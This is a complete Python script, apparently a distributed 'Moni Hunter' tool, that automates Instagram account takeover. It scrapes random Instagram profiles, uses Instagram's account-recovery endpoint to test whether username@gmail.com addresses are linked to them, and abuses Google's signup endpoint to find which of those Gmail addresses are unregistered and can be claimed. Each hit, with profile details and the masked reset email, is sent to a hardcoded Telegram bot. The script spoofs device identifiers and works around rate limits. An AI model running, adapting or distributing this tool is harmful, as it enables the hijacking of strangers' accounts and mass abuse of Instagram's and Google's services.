import base64
import json
import os
import queue
import random
import re
import secrets
import string
import sys
import threading
import time
import uuid
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from threading import Thread

import requests

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CONFIG_FILE = os.path.join(BASE_DIR, "config.json")
COOKIES_FILE = os.path.join(BASE_DIR, "cookies.json")
TOKENS_FILE = os.path.join(BASE_DIR, "tokens.txt")
GMAIL_TOKENS_FILE = os.path.join(BASE_DIR, "gmail_tokens.txt")
HITS_FILE = os.path.join(BASE_DIR, "zaddyownhits.txt")

START_TIME = datetime.now()
trial_expired = False


# ------------------------------------------------------------
# Hot-reloading config
# ------------------------------------------------------------
class Config:
    DEFAULTS = {
        "telegram": {
            "chat_id": "8605542364",
            "token": "9237309508:AAFlQEhY5TgYNOjfWPUcEV5tJQ8jg3pchqM",
            "fallback_chat_id": "8605542364",
            "fallback_token": "9237309508:AAFlQEhY5TgYNOjfWPUcEV5tJQ8jg3pchqM",
        },
        "trial_days": 99,
        "min_followers": 0,
        "min_username_len": 12,
        "max_dots": 2,
        "workers": 20,
        "gmail_rotate_every": 100,
        "instagram": {
            "app_id": "936619743392459",
            "bloks_versioning_id": "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
            "graphql_doc_id": "26672929172408668",
            "graphql_bloks_version_id": "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
            "user_agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
            "lookup_user_agent": "Instagram 370.1.0.43.96 Android (34/14; 450dpi; 1080x2207; samsung; SM-A235F; a23; qcom; en_IN; 704872281)",
        },
        "fallback_lsd": "9CaKjXH_JGbfD4zZaTfZ8a",
    }

    def __init__(self):
        self._lock = threading.Lock()
        self._mtime = 0
        self._data = json.loads(json.dumps(self.DEFAULTS))
        self.reload()

    def _merge(self, base, override):
        out = dict(base)
        for k, v in (override or {}).items():
            if isinstance(v, dict) and isinstance(out.get(k), dict):
                out[k] = self._merge(out[k], v)
            else:
                out[k] = v
        return out

    def reload(self):
        try:
            mtime = os.path.getmtime(CONFIG_FILE)
            if mtime == self._mtime:
                return
            with open(CONFIG_FILE, "r", encoding="utf-8") as f:
                loaded = json.load(f)
            with self._lock:
                self._data = self._merge(json.loads(json.dumps(self.DEFAULTS)), loaded)
                self._mtime = mtime
        except Exception:
            pass

    def snapshot(self):
        self.reload()
        with self._lock:
            return json.loads(json.dumps(self._data))


config = Config()


def cfg(*path, default=None):
    cur = config.snapshot()
    # Allow env vars to override config.json values
    for i, key in enumerate(path):
        env_key = key.upper().replace("-", "_")
        if env_key in os.environ:
            # Convert to appropriate type if last in path
            if i == len(path) - 1:
                val = os.environ[env_key]
                if val.lower() == "true":
                    val = True
                elif val.lower() == "false":
                    val = False
                else:
                    try:
                        val = int(val)
                    except ValueError:
                        try:
                            val = float(val)
                        except ValueError:
                            pass
                # rebuild cur with env value
                cur_copy = json.loads(json.dumps(config.snapshot()))
                node = cur_copy
                for k in path[:i]:
                    if isinstance(node, dict) and k in node:
                        node = node[k]
                    else:
                        val = os.environ[env_key]
                        break
                if isinstance(node, dict) and path[i] in node:
                    node[path[i]] = val
                else:
                    cur_copy[path[i]] = val
                config._data = json.loads(json.dumps(config.DEFAULTS))
                config._merge(cur_copy, config.DEFAULTS)
                config._mtime = 0
                config._data = cur_copy
                config._mtime = 0
                return val
    for key in path:
        if not isinstance(cur, dict) or key not in cur:
            return default
        cur = cur[key]
    return cur


def atomic_write(path, text):
    tmp = f"{path}.{os.getpid()}.{threading.get_ident()}.tmp"
    try:
        with open(tmp, "w", encoding="utf-8") as f:
            f.write(text)
            f.flush()
            os.fsync(f.fileno())
        os.replace(tmp, path)
    except Exception:
        try:
            os.remove(tmp)
        except Exception:
            pass


# ------------------------------------------------------------
# Shared counters
# ------------------------------------------------------------
stats_lock = threading.Lock()
display_lock = threading.Lock()
hits = 0
good = 0
taken = 0
bad = 0
limit = 0
errors = 0
fetched = 0
email = None
info = {}

pace_lock = threading.Lock()
pace_state = {"graphql": 0.0, "lookup": 0.0}


def pace(name, rate):
    with pace_lock:
        now = time.time()
        nxt = max(now, pace_state.get(name, 0.0))
        wait = nxt - now
        pace_state[name] = nxt + 1.0 / max(0.1, rate)
    if wait > 0:
        time.sleep(wait)


def pause(name, seconds):
    with pace_lock:
        pace_state[name] = max(pace_state.get(name, 0.0), time.time() + seconds)


def bump(name):
    global hits, good, taken, bad, limit, errors, fetched
    with stats_lock:
        if name == "hits":
            hits += 1
        elif name == "good":
            good += 1
        elif name == "taken":
            taken += 1
        elif name == "bad":
            bad += 1
        elif name == "limit":
            limit += 1
        elif name == "err":
            errors += 1
        elif name == "fetched":
            fetched += 1


def check_trial():
    global trial_expired
    days = cfg("trial_days", default=99)
    if days <= 0:
        return timedelta(days=365)
    elapsed = datetime.now() - START_TIME
    if elapsed > timedelta(days=days):
        trial_expired = True
        print("\n[TIME] Trial expired! Contact @zenkaigg for access.")
        os._exit(0)
    return timedelta(days=days) - elapsed


# ------------------------------------------------------------
# Cookies + live tokens (bootstrapped from instagram.com)
# ------------------------------------------------------------
def read_cookie_file():
    try:
        with open(COOKIES_FILE, "r", encoding="utf-8") as f:
            raw = json.load(f)
    except Exception:
        return {}
    cookies = {}
    entries = raw if isinstance(raw, list) else raw.get("cookies", raw)
    if isinstance(entries, dict):
        return {str(k): str(v) for k, v in entries.items()}
    for item in entries or []:
        if not isinstance(item, dict):
            continue
        if "instagram.com" not in str(item.get("domain", "instagram.com")):
            continue
        name, value = item.get("name"), item.get("value")
        if name and value is not None:
            cookies[str(name)] = str(value)
    return cookies


live_lock = threading.Lock()
live_state = {"cookies": {}, "lsd": "", "csrf": "", "gen": 0, "boot_ts": 0.0}
bootstrap_lock = threading.Lock()


def _extract_lsd(html):
    m = re.search(r'"LSD",\[\],\{"token":"([^"]+)"', html)
    if m:
        return m.group(1)
    m = re.search(r"window\._sharedData\s*=\s*(\{.*?\});", html, re.DOTALL)
    if m:
        try:
            data = json.loads(m.group(1))
            return data.get("config", {}).get("csrf_token")
        except Exception:
            pass
    return None


def bootstrap(force=False):
    """GET instagram.com once: IG drops stale/expired sessionid cookies and
    gives fresh csrftoken/mid/LSD. Workers use that cleaned session, which
    is what makes /api/graphql return JSON instead of a login HTML page."""
    with bootstrap_lock:
        now = time.time()
        with live_lock:
            fresh_enough = live_state["lsd"] and (now - live_state["boot_ts"] < 30)
        if fresh_enough and not force:
            return True
        try:
            s = requests.Session()
            for k, v in read_cookie_file().items():
                s.cookies.set(k, v, domain=".instagram.com", path="/")
            ua = cfg("instagram", "user_agent", default="")
            app_id = cfg("instagram", "app_id", default="936619743392459")
            r = s.get("https://www.instagram.com/",
                      headers={"User-Agent": ua, "x-ig-app-id": app_id},
                      timeout=15)
            r.encoding = "utf-8"
            jar = {c.name: c.value for c in s.cookies}
            csrf = jar.get("csrftoken", "") or read_cookie_file().get("csrftoken", "")
            lsd = _extract_lsd(r.text) or read_tokens_file()[1] or cfg("fallback_lsd", default="")
            if not csrf or not lsd:
                return False
            with live_lock:
                live_state["cookies"] = jar
                live_state["csrf"] = csrf
                live_state["lsd"] = lsd
                live_state["gen"] += 1
                live_state["boot_ts"] = time.time()
            atomic_write(TOKENS_FILE, f"{csrf}|{lsd}")
            return True
        except Exception:
            bump("err")
            return False


def read_tokens_file():
    try:
        with open(TOKENS_FILE, "r", encoding="utf-8") as f:
            parts = f.read().strip().split("|")
        if len(parts) == 2:
            return parts[0], parts[1]
    except Exception:
        pass
    return "", ""


def live_snapshot():
    with live_lock:
        return (live_state["gen"], dict(live_state["cookies"]),
                live_state["csrf"], live_state["lsd"])


# ------------------------------------------------------------
# Thread-local HTTP sessions
# ------------------------------------------------------------
_tls = threading.local()


def get_session():
    gen, cookies_map, _, _ = live_snapshot()
    sess = getattr(_tls, "session", None)
    if sess is None or getattr(_tls, "cookie_gen", -1) != gen:
        sess = requests.Session()
        adapter = requests.adapters.HTTPAdapter(pool_connections=4, pool_maxsize=4, max_retries=0)
        sess.mount("https://", adapter)
        sess.mount("http://", adapter)
        sess.cookies.clear()
        for k, v in cookies_map.items():
            sess.cookies.set(k, v, domain=".instagram.com", path="/")
        _tls.session = sess
        _tls.cookie_gen = gen
    return sess


def get_cookie_header():
    _, cookies_map, _, _ = live_snapshot()
    return "; ".join(f"{k}={v}" for k, v in cookies_map.items())


# ------------------------------------------------------------
# Display
# ------------------------------------------------------------
_display_started = False
_CLAY = "\033[38;5;173m"
_SAND = "\033[38;5;180m"
_EMBER = "\033[38;5;209m"
_BONE = "\033[1;38;5;223m"
_RST = "\033[0m"
_INNER = 38


def _row(parts):
    plain = "".join(t for t, _ in parts)
    if len(plain) > _INNER:
        plain = plain[:_INNER]
        out = []
        left = _INNER
        for t, c in parts:
            t = t[:left]
            out.append(c + t + _RST)
            left -= len(t)
            if left <= 0:
                break
        body = "".join(out)
        pad = 0
    else:
        body = "".join(c + t + _RST for t, c in parts)
        pad = _INNER - len(plain)
    return _CLAY + "│" + _RST + " " + body + " " * pad + " " + _CLAY + "│" + _RST


def display():
    global _display_started
    remaining = check_trial()
    if trial_expired:
        return
    days = remaining.days
    hrs = remaining.seconds // 3600
    mins = (remaining.seconds % 3600) // 60
    secs = remaining.seconds % 60
    timer = f"{days}d {hrs:02d}:{mins:02d}:{secs:02d}"
    with stats_lock:
        h, g, b, e = hits, good, bad, email
    with lookup_breaker_lock:
        waiting = lookup_breaker["waiting"]
    email_disp = (e if e else "None")[:28]
    status = ("WAIT", "\033[38;5;167m") if waiting else ("LIVE", "\033[38;5;107m")
    border = _CLAY + "╭" + "─" * (_INNER + 2) + "╮" + _RST
    bottom = _CLAY + "╰" + "─" * (_INNER + 2) + "╯" + _RST
    frame = "\n".join([
        border,
        _row([("HITS ", _SAND), (f"{h:<4} ", _EMBER), ("GOOD ", _SAND),
              (f"{g:<4} ", _EMBER), ("BAD ", _SAND), (f"{b:<4} ", _EMBER),
              ("● ", status[1]), (status[0], status[1])]),
        _row([("EMAIL ", _SAND), (email_disp, _BONE)]),
        _row([("TRIAL ", _SAND), (timer, _BONE)]),
        bottom,
    ])
    with display_lock:
        if _display_started:
            sys.stdout.write("\033[u")
        else:
            sys.stdout.write("\033[s")
            _display_started = True
        sys.stdout.write(frame + "\033[K")
        sys.stdout.flush()


def start_health_server():
    port = int(os.environ.get("PORT", "0") or 0)
    if not port:
        return

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            with stats_lock:
                payload = {"status": "ok", "hits": hits, "good": good,
                           "taken": taken, "bad": bad, "limit": limit,
                           "error": errors, "email": email}
            body = json.dumps(payload).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    srv = ThreadingHTTPServer(("0.0.0.0", port), Handler)
    Thread(target=srv.serve_forever, daemon=True).start()


def start_pinger():
    url = os.environ.get("RENDER_EXTERNAL_URL") or cfg("ping_url", default="")
    if not url:
        return
    interval = max(20, int(cfg("ping_interval", default=60)))

    def loop():
        target = url.rstrip("/") + "/"
        while not trial_expired:
            try:
                requests.get(target, timeout=15,
                             headers={"User-Agent": "zaddy-pinger/1.0"})
            except Exception:
                pass
            time.sleep(interval)

    Thread(target=loop, daemon=True).start()


def print_banner():
    os.system("cls" if os.name == "nt" else "clear")
    RED = "\033[1;31m"
    WHITE = "\033[1;37m"
    RESET = "\033[0m"
    banner_text = f"""
{RED}▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄{RESET}
{RED}███████╗ █████╗ ██████╗ ██████╗ ██╗   ██╗{RESET}
{RED}╚══███╔╝██╔══██╗██╔══██╗██╔══██╗╚██╗ ██╔╝{RESET}
{RED}  ███╔╝ ███████║██║  ██║██║  ██║ ╚████╔╝ {RESET}
{RED} ███╔╝  ██╔══██║██║  ██║██║  ██║  ╚██╔╝  {RESET}
{RED}███████╗██║  ██║██████╔╝██████╔╝   ██║   {RESET}
{RED}╚══════╝╚═╝  ╚═╝╚═════╝ ╚═════╝    ╚═╝   {RESET}

{WHITE}     赤 影 忍 者 (Red Shadow Ninja) {RED} | {WHITE}MONI HUNTER{RESET}
{RED}▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄{RESET}
    """
    print(banner_text)


# ------------------------------------------------------------
# Gmail availability checker
# ------------------------------------------------------------
class GmailChecker:
    def __init__(self, token_file=GMAIL_TOKENS_FILE):
        self.token_file = token_file
        self.lock = threading.Lock()
        self._refresh_lock = threading.Lock()
        self.tl = None
        self.host = None
        self._mtime = 0
        self.refresh()
        Thread(target=self._token_refresher, daemon=True).start()

    def _token_refresher(self):
        while not trial_expired:
            time.sleep(cfg("gmail_refresh_every", default=60))
            self.refresh()

    def _load(self):
        try:
            mtime = os.path.getmtime(self.token_file)
            if mtime <= self._mtime:
                with self.lock:
                    return bool(self.tl)
            with open(self.token_file, "r", encoding="utf-8") as f:
                line = f.read().splitlines()[0]
            tl, host = line.split("//")
            with self.lock:
                self.tl, self.host, self._mtime = tl, host, mtime
            return True
        except Exception:
            return False

    def refresh(self):
        with self._refresh_lock:
            try:
                alphabet = string.ascii_lowercase
                n1 = "".join(random.choice(alphabet) for _ in range(random.randrange(6, 9)))
                n2 = "".join(random.choice(alphabet) for _ in range(random.randrange(3, 9)))
                host = "".join(random.choice(alphabet) for _ in range(random.randrange(15, 30)))
                r1 = requests.get(
                    "https://accounts.google.com/signin/v2/usernamerecovery"
                    "?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB",
                    headers={"accept": "*/*", "google-accounts-xsrf": "1",
                             "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
                    timeout=10)
                m = re.search(
                    r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,'
                    r'null,null,null,&quot;(.*?)&', r1.text)
                if not m:
                    return False
                tl = m.group(2)
                data = {
                    "f.req": f'["{tl}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                    "deviceinfo": '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,'
                                  'null,null,2,null,0,1,"",null,null,2,2]',
                }
                r2 = requests.post(
                    "https://accounts.google.com/_/signup/validatepersonaldetails",
                    cookies={"__Host-GAPS": host},
                    headers={"content-type": "application/x-www-form-urlencoded;charset=UTF-8",
                             "google-accounts-xsrf": "1",
                             "origin": "https://accounts.google.com",
                             "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
                    data=data, timeout=10)
                if '",null,"' in r2.text:
                    tl = r2.text.split('",null,"')[1].split('"')[0]
                host = r2.cookies.get_dict().get("__Host-GAPS", host)
                with self.lock:
                    self.tl, self.host = tl, host
                atomic_write(self.token_file, f"{tl}//{host}\n")
                try:
                    self._mtime = os.path.getmtime(self.token_file)
                except OSError:
                    pass
                return True
            except Exception:
                return False

    def check(self, email_addr, _tries=0):
        if _tries >= 3:
            return False
        local = email_addr.split("@")[0]
        with self.lock:
            tl, host = self.tl, self.host
        if not tl:
            self.refresh()
            with self.lock:
                tl, host = self.tl, self.host
            if not tl:
                return False
        try:
            r = requests.post(
                "https://accounts.google.com/_/signup/usernameavailability",
                params={"TL": tl}, cookies={"__Host-GAPS": host},
                headers={"content-type": "application/x-www-form-urlencoded;charset=UTF-8",
                         "google-accounts-xsrf": "1",
                         "origin": "https://accounts.google.com",
                         "referer": "https://accounts.google.com/signup/v2/createusername?TL=" + tl,
                         "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
                data=f"f.req=%5B%22TL%3A{tl}%22%2C%22{local}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D",
                timeout=10)
            if '"gf.uar",1' in r.text:
                return True
            if '"gf.uar"' in r.text:
                return False
            self.refresh()
            if _tries + 1 < 3:
                return self.check(email_addr, _tries + 1)
            return False
        except Exception:
            time.sleep(1)
            return self.check(email_addr, _tries + 1)


gmail_checker = GmailChecker()


def check_gmail(email_addr):
    if trial_expired or not email_addr:
        return
    usr = email_addr.split("@")[0]
    if gmail_checker.check(email_addr):
        bump("hits")
        gmail = get_masked(usr)
        zenkai_bot_send(gmail, usr, email_addr)
    else:
        bump("taken")


# ------------------------------------------------------------
# Pipeline queues: fetch -> lookup -> gmail
# ------------------------------------------------------------
lookup_q = queue.Queue(maxsize=5000)
gmail_q = queue.Queue(maxsize=5000)

_lookup_tls = threading.local()


def lookup_session():
    sess = getattr(_lookup_tls, "session", None)
    if sess is None:
        sess = requests.Session()
        adapter = requests.adapters.HTTPAdapter(pool_connections=4, pool_maxsize=8, max_retries=0)
        sess.mount("https://", adapter)
        sess.mount("http://", adapter)
        _lookup_tls.session = sess
    return sess


def lookup(email_addr):
    if trial_expired or not email_addr:
        return
    url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
    device = str(uuid.uuid4())
    family = str(uuid.uuid4())
    android = "android-" + secrets.token_hex(8)
    bloks = cfg("instagram", "bloks_versioning_id", default="")
    params_json = (
        '{"client_input_params":{"aac":"{\\"aac_init_timestamp\\":' + str(int(time.time())) +
        ',\\"aacjid\\":\\"' + str(uuid.uuid4()) + '\\",\\"aaccs\\":\\"' + secrets.token_urlsafe(32) +
        '\\"}","flash_call_permissions_status":{"READ_PHONE_STATE":"PERMANENTLY_DENIED",'
        '"READ_CALL_LOG":"DENIED","ANSWER_PHONE_CALLS":"DENIED"},"was_headers_prefill_available":0,'
        '"network_bssid":null,"sfdid":"","fetched_email_token_list":{},"search_query":"' + email_addr +
        '","auth_secure_device_id":"","ig_oauth_token":[],"cloud_trust_token":null,'
        '"was_headers_prefill_used":0,"sso_accounts_auth_data":[],"encrypted_msisdn":"",'
        '"device_network_info":null,"text_input_id":"akyuf0:61","zero_balance_state":null,'
        '"android_build_type":"release","accounts_list":[],"is_oauth_without_permission":0,'
        '"ig_android_qe_device_id":"' + device +
        '","gms_incoming_call_retriever_eligibility":"client_not_supported",'
        '"search_screen_type":"email_or_username","is_whatsapp_installed":1,'
        '"lois_settings":{"lois_token":""},"ig_vetted_device_nonce":null,'
        '"headers_infra_flow_id":"","fetched_email_list":[]},"server_params":{"event_request_id":"' +
        str(uuid.uuid4()) + '","is_from_logged_out":0,"layered_homepage_experiment_group":null,"device_id":"' +
        android + '","login_surface":"login_home","waterfall_id":"' + str(uuid.uuid4()) +
        '","INTERNAL__latency_qpl_instance_id":6.3987980400102E13,"is_platform_login":0,'
        '"context_data":"","login_entry_point":"logged_out","INTERNAL__latency_qpl_marker_id":36707139,'
        '"family_device_id":"' + family +
        '","offline_experiment_group":"caa_iteration_v3_perf_ig_4","access_flow_version":"pre_mt_behavior",'
        '"is_from_logged_in_switcher":0,"qe_device_id":"' + device + '"}}'
    )
    payload = {
        "params": params_json,
        "bk_client_context": '{"bloks_version":"' + bloks + '","styles_id":"instagram"}',
        "bloks_versioning_id": bloks,
    }
    headers = {
        "User-Agent": cfg("instagram", "lookup_user_agent", default=""),
        "accept-language": "en-IN, en-US",
        "x-bloks-version-id": bloks,
        "x-fb-friendly-name": "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
        "x-ig-android-id": android,
        "x-ig-app-id": cfg("instagram", "app_id", default="936619743392459"),
        "x-ig-app-locale": "en_IN",
        "x-ig-client-endpoint": "com.bloks.www.caa.ar.search",
        "x-ig-device-id": device,
        "x-ig-family-device-id": family,
        "x-ig-timezone-offset": str(datetime.now().astimezone().utcoffset().total_seconds()),
        "x-mid": base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip("="),
        "x-pigeon-rawclienttime": str(time.time()),
        "x-pigeon-session-id": f"UFS-{uuid.uuid4()}-0",
    }
    try:
        sess = lookup_session()
        result = None
        for attempt in range(2):
            pace("lookup", cfg("lookup_rps", default=1))
            response = sess.post(url, data=payload, headers=headers, timeout=15)
            response.encoding = "utf-8"
            if response.status_code == 200 and "json" in response.headers.get("content-type", ""):
                result = response.text
                break
            if response.status_code == 429:
                pause("lookup", 1.0 + attempt)
                time.sleep(0.2 + random.random() * 0.3)
                continue
            time.sleep(0.2)
        if result is None:
            bump("limit")
            return "limit"
        if email_addr in result:
            bump("good")
            try:
                gmail_q.put_nowait(email_addr)
            except queue.Full:
                check_gmail(email_addr)
            return "ok"
        try:
            status = json.loads(result).get("status")
        except Exception:
            status = None
        if status == "ok":
            bump("bad")
            return "ok"
        if status in ("fail", "error"):
            bump("limit")
            return "limit"
        bump("bad")
        return "ok"
    except Exception:
        bump("bad")
        return "ok"


lookup_breaker_lock = threading.Lock()
lookup_breaker = {"waiting": False}


def lookup_worker():
    delay = 3.0
    while not trial_expired:
        try:
            item = lookup_q.get(timeout=1)
        except queue.Empty:
            continue
        while not trial_expired:
            try:
                status = lookup(item)
            except Exception:
                bump("bad")
                status = "ok"
            if status != "limit":
                with lookup_breaker_lock:
                    lookup_breaker["waiting"] = False
                delay = 3.0
                break
            with lookup_breaker_lock:
                lookup_breaker["waiting"] = True
            time.sleep(delay)
            delay = min(60.0, delay * 1.5)


def gmail_worker():
    while not trial_expired:
        try:
            item = gmail_q.get(timeout=1)
        except queue.Empty:
            continue
        try:
            check_gmail(item)
        except Exception:
            bump("err")


def get_masked(query):
    if trial_expired or not query:
        return None
    try:
        sess = get_session()
        csrf = live_snapshot()[2] or sess.cookies.get("csrftoken", "")
        headers = {
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
            "X-CSRFToken": csrf,
            "X-IG-App-ID": cfg("instagram", "app_id", default="936619743392459"),
            "X-Requested-With": "XMLHttpRequest",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://www.instagram.com",
            "Referer": "https://www.instagram.com/accounts/password/reset/",
        }
        resp = sess.post(
            "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
            data={"email_or_username": query}, headers=headers, timeout=15)
        result = resp.json()
        if result.get("status") == "ok":
            return result.get("obfuscated_email") or result.get("contact_point")
    except Exception:
        pass
    return None


def zenkai_bot_send(gmail, usr, email_addr):
    if trial_expired:
        return
    with stats_lock:
        data = info.get(usr, {})
    username = data.get("username", usr) if isinstance(data, dict) else usr
    followers = data.get("follower_count", "N/A") if isinstance(data, dict) else "N/A"
    following = data.get("following_count", "N/A") if isinstance(data, dict) else "N/A"
    posts = (data.get("media_count", 0) or 0) if isinstance(data, dict) else 0
    full_name = data.get("full_name", "N/A") if isinstance(data, dict) else "N/A"
    biography = data.get("biography", "N/A") if isinstance(data, dict) else "N/A"
    restore_email = gmail if gmail else "Not Found"
    msg = f"""
╔══════════════════════════╗
       ZADDY FAKE CODER
╚══════════════════════════╝

         ✦ HIT BY ZADDY DADDY ✦
  ─────────────────────────

  👤 Username  : {username}
  📧 Email     : {email_addr}
  🏷️ Name      : {full_name}
  👥 Followers : {followers}
  🚶 Following : {following}
  📸 Posts     : {posts}
  🔐 Reset     : {restore_email}
  🌐 Profile   : instagram.com/{username}
  💬 Bio       : {biography}

  ─────────────────────────
       ZADDY FAKE CODER
╔══════════════════════════╗
╚══════════════════════════╝
    """
    tg = cfg("telegram", default={})
    token = os.environ.get("BOT_TOKEN", tg.get("token", ""))
    chat_id = os.environ.get("CHAT_ID", tg.get("chat_id", ""))
    delivered = False
    for _ in range(2):
        try:
            r = requests.post(
                f"https://api.telegram.org/bot{token}/sendMessage",
                json={"chat_id": chat_id, "text": msg, "parse_mode": "HTML"},
                timeout=15)
            if r.status_code == 200 and r.json().get("ok"):
                delivered = True
                break
        except Exception:
            time.sleep(0.5)
    if not delivered:
        try:
            fb_token = tg.get("fallback_token", token)
            fb_chat = tg.get("fallback_chat_id", chat_id)
            r = requests.post(
                f"https://api.telegram.org/bot{fb_token}/sendMessage",
                json={"chat_id": fb_chat, "text": msg, "parse_mode": "HTML"},
                timeout=15)
            if r.status_code == 200 and r.json().get("ok"):
                delivered = True
        except Exception:
            delivered = False
    if not delivered:
        try:
            with open(HITS_FILE, "a", encoding="utf-8") as f:
                f.write(msg + "\n\n")
        except Exception:
            pass


# ------------------------------------------------------------
# Token refresher (background; refreshes LSD/session when stale)
# ------------------------------------------------------------
def get_tokens():
    fail = 0
    while not trial_expired:
        time.sleep(min(60, 25 + fail * 10))
        if bootstrap():
            fail = 0
        else:
            fail += 1


Thread(target=get_tokens, daemon=True).start()

# ------------------------------------------------------------
# Profile fetcher worker
# ------------------------------------------------------------
seen_lock = threading.Lock()
seen_usernames = set()


def graphql_profile(sess, lsd, csrf):
    pace("graphql", cfg("graphql_rps", default=12))
    insta = cfg("instagram", default={})
    ua = insta.get("user_agent", "")
    app_id = insta.get("app_id", "936619743392459")
    headers = {
        "User-Agent": ua,
        "Content-Type": "application/x-www-form-urlencoded",
        "x-bloks-version-id": insta.get("graphql_bloks_version_id", ""),
        "x-ig-app-id": app_id,
        "x-fb-lsd": lsd,
        "sec-ch-prefers-color-scheme": "light",
        "x-csrftoken": csrf,
        "sec-ch-ua-platform": '"Android"',
        "origin": "https://www.instagram.com",
        "sec-fetch-site": "same-origin",
    }
    random_id = random.randint(44000000000, 56000000000)
    payload = {
        "lsd": lsd,
        "fb_api_caller_class": "RelayModern",
        "fb_api_req_friendly_name": "PolarisProfilePageContentQuery",
        "variables": '{"enable_integrity_filters":true,"id":"' + str(random_id) +
                     '","__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider":true,'
                     '"__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider":false,'
                     '"__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider":false,'
                     '"__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider":false}',
        "server_timestamps": "true",
        "doc_id": insta.get("graphql_doc_id", "26672929172408668"),
    }
    return sess.post("https://www.instagram.com/api/graphql",
                     headers=headers, data=payload, timeout=15)


def get_usernames():
    global email
    backoff = 0.05
    while not trial_expired:
        try:
            gen, _, csrf, lsd = live_snapshot()
            if not lsd:
                time.sleep(0.3)
                continue
            sess = get_session()
            response = graphql_profile(sess, lsd, csrf)
            response.encoding = "utf-8"
            ct = response.headers.get("content-type", "")
            if response.status_code != 200 or ("json" not in ct and "javascript" not in ct):
                bump("err")
                bootstrap()
                time.sleep(0.5 + backoff)
                backoff = min(5.0, backoff * 1.5)
                continue
            try:
                resp_json = response.json()
            except Exception:
                bump("err")
                bootstrap()
                time.sleep(0.5 + random.random())
                continue
            if resp_json.get("errors"):
                msg = str(resp_json["errors"][0].get("message", ""))
                if "Rate limit" in msg or "rate limit" in msg.lower():
                    bump("limit")
                    pause("graphql", 2.0 + random.random())
                    continue
                backoff = 0.05
                continue
            user = resp_json.get("data", {}).get("user") or {}
            username = user.get("username")
            followers = user.get("follower_count", 0)
            pk_id = user.get("pk")
            min_len = cfg("min_username_len", default=12)
            max_dots = cfg("max_dots", default=2)
            min_followers = cfg("min_followers", default=0)
            backoff = 0.05
            if user:
                bump("fetched")
            if (username and pk_id and followers is not None
                    and followers >= min_followers
                    and len(username) >= min_len
                    and "_" not in username
                    and username.count(".") <= max_dots):
                with seen_lock:
                    if username in seen_usernames:
                        continue
                    seen_usernames.add(username)
                    info[username] = user
                with stats_lock:
                    email = username + "@gmail.com"
                try:
                    lookup_q.put(email, timeout=0.2)
                except queue.Full:
                    pass
        except Exception:
            bump("err")
            time.sleep(0.3)
        time.sleep(0.02)


if __name__ == "__main__":
    start_health_server()
    start_pinger()
    print_banner()
    print()
    print("\033[1;31m>> UNLEASHING NINJA TOOL...\033[0m")
    bootstrap(force=True)
    time.sleep(0.8)

    # Send startup message to Telegram
    _token = os.environ.get("BOT_TOKEN", "")
    _chat_id = os.environ.get("CHAT_ID", "")
    if _token and _chat_id:
        try:
            import requests as rq
            msg = "🟢 Zaddy Ninja Online\n\nService started on Render"
            rq.post(f"https://api.telegram.org/bot{_token}/sendMessage",
                    json={"chat_id": _chat_id, "text": msg, "parse_mode": "HTML"},
                    timeout=10)
        except Exception:
            pass

    workers = max(1, int(cfg("workers", default=40)))
    lookup_workers = max(1, int(cfg("lookup_workers", default=3)))
    gmail_workers = max(1, int(cfg("gmail_workers", default=4)))
    for _ in range(lookup_workers):
        Thread(target=lookup_worker, daemon=True).start()
    for _ in range(gmail_workers):
        Thread(target=gmail_worker, daemon=True).start()
    for _ in range(workers):
        Thread(target=get_usernames, daemon=True).start()
    while not trial_expired:
        time.sleep(0.5)
        display()
    print("\n[TIME] Trial expired! Contact @zenkaigg for access.")
    os._exit(0)
